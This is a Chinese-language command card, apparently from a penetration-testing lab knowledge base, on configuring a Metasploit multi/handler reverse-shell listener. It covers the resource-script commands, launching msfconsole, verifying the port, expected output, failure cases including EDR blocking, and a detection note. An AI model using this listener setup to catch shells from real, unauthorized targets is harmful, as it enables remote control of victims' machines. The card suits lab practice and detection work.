# multi/handler 监听（R-MSF-06）

- 服务：`exploit/multi/handler` 反向监听 ｜ 端口：`<LPORT>/tcp` ｜ 动作：写 handler 资源脚本、启动监听并验证端口就绪 ｜ 工具：`msfconsole`、`printf`、`ss` ｜ 适用系统与版本：Linux 攻击机（Kali Rolling）；Metasploit Framework 6.5.x（核对版本 6.5.7-dev） ｜ 前提：已生成对应载荷；`<LHOST>` 为攻击方地址、`<LPORT>` 为本机空闲端口 ｜ 占位符：`<PAYLOAD>`、`<LHOST>`、`<LPORT>`、`<RC_FILE>` ｜ 证据状态：靶场实测

## handler 资源脚本

`printf '%s\n' 'use exploit/multi/handler' 'set PAYLOAD <PAYLOAD>' 'set LHOST <LHOST>' 'set LPORT <LPORT>' 'set ExitOnSession false' 'run -j' > <RC_FILE>`
条件：需要把 handler 配置写成资源脚本时使用；`<PAYLOAD>` 与生成载荷时完全一致。
作用：`printf '%s\n'` 把各条控制台命令逐行写入 `<RC_FILE>`：选中 `multi/handler`、设载荷/地址/端口、保持会话、后台运行。
`msfconsole -q -r <RC_FILE>`
条件：资源脚本已写好，启动 msfconsole 执行该脚本时使用。
作用：`-q` 静默 banner，`-r` 启动后顺序执行脚本。
`ss -lnt | grep ':<LPORT> '`
条件：确认 handler 正在等待反连后再触发目标侧载荷，避免时序竞态。
作用：`ss -lnt` 列出本机 TCP 监听，`grep` 过滤目标端口。

## 预期输出与失败分支

- 脚本执行回显 `[*] Using configured payload generic/shell_reverse_tcp`（未 `set PAYLOAD` 时的默认值），随后 `PAYLOAD => <PAYLOAD>`、`LHOST => <LHOST>`、`LPORT => <LPORT>`、`ExitOnSession => false`。
- `[*] Exploit running as background job 0.` 与 `[*] Exploit completed, but no session was created.`（handler 等待反连时的常态）。
- `[!] You are binding to a loopback address by setting LHOST to ...`：`<LHOST>` 为回环地址时的提示，同机靶场属预期。
- `[*] Started reverse TCP handler on <LHOST>:<LPORT>` 出现才是监听真正就绪；在 WSL 等慢环境从启动到监听就绪可能需要数十秒，脚本里如用 `sleep` 要留足时间，或用 `ss -lnt | grep -q ':<LPORT> '` 轮询。
- `ExitOnSession false` 让监听在会话结束后继续保留，可接多个反连。
- `ss -lnt | grep ':<LPORT> '` 有输出（`LISTEN` 行）说明端口已监听。
- 一直没有 `Started reverse TCP handler`：msfconsole 还在初始化，等久一点或查 `jobs`。
- 收到连接但无会话：载荷与 `PAYLOAD` 不一致、或被防火墙/EDR 拦截，见 [失败判读.md](失败判读.md)。
- 端口占用：换 `<LPORT>`，回收端口用 `sessions -k` 或结束进程。

## 对应检测观测

- 本机监听端口属于攻击方行为；目标侧观测点是异常外连（反连）到 `<LHOST>:<LPORT>`，见 [检测观测.md](../Shellcode命令卡/检测观测.md)。

## 来源与许可

- Metasploit Framework 6.5.x 靶场实测（核对版本 6.5.7-dev）；许可 BSD。
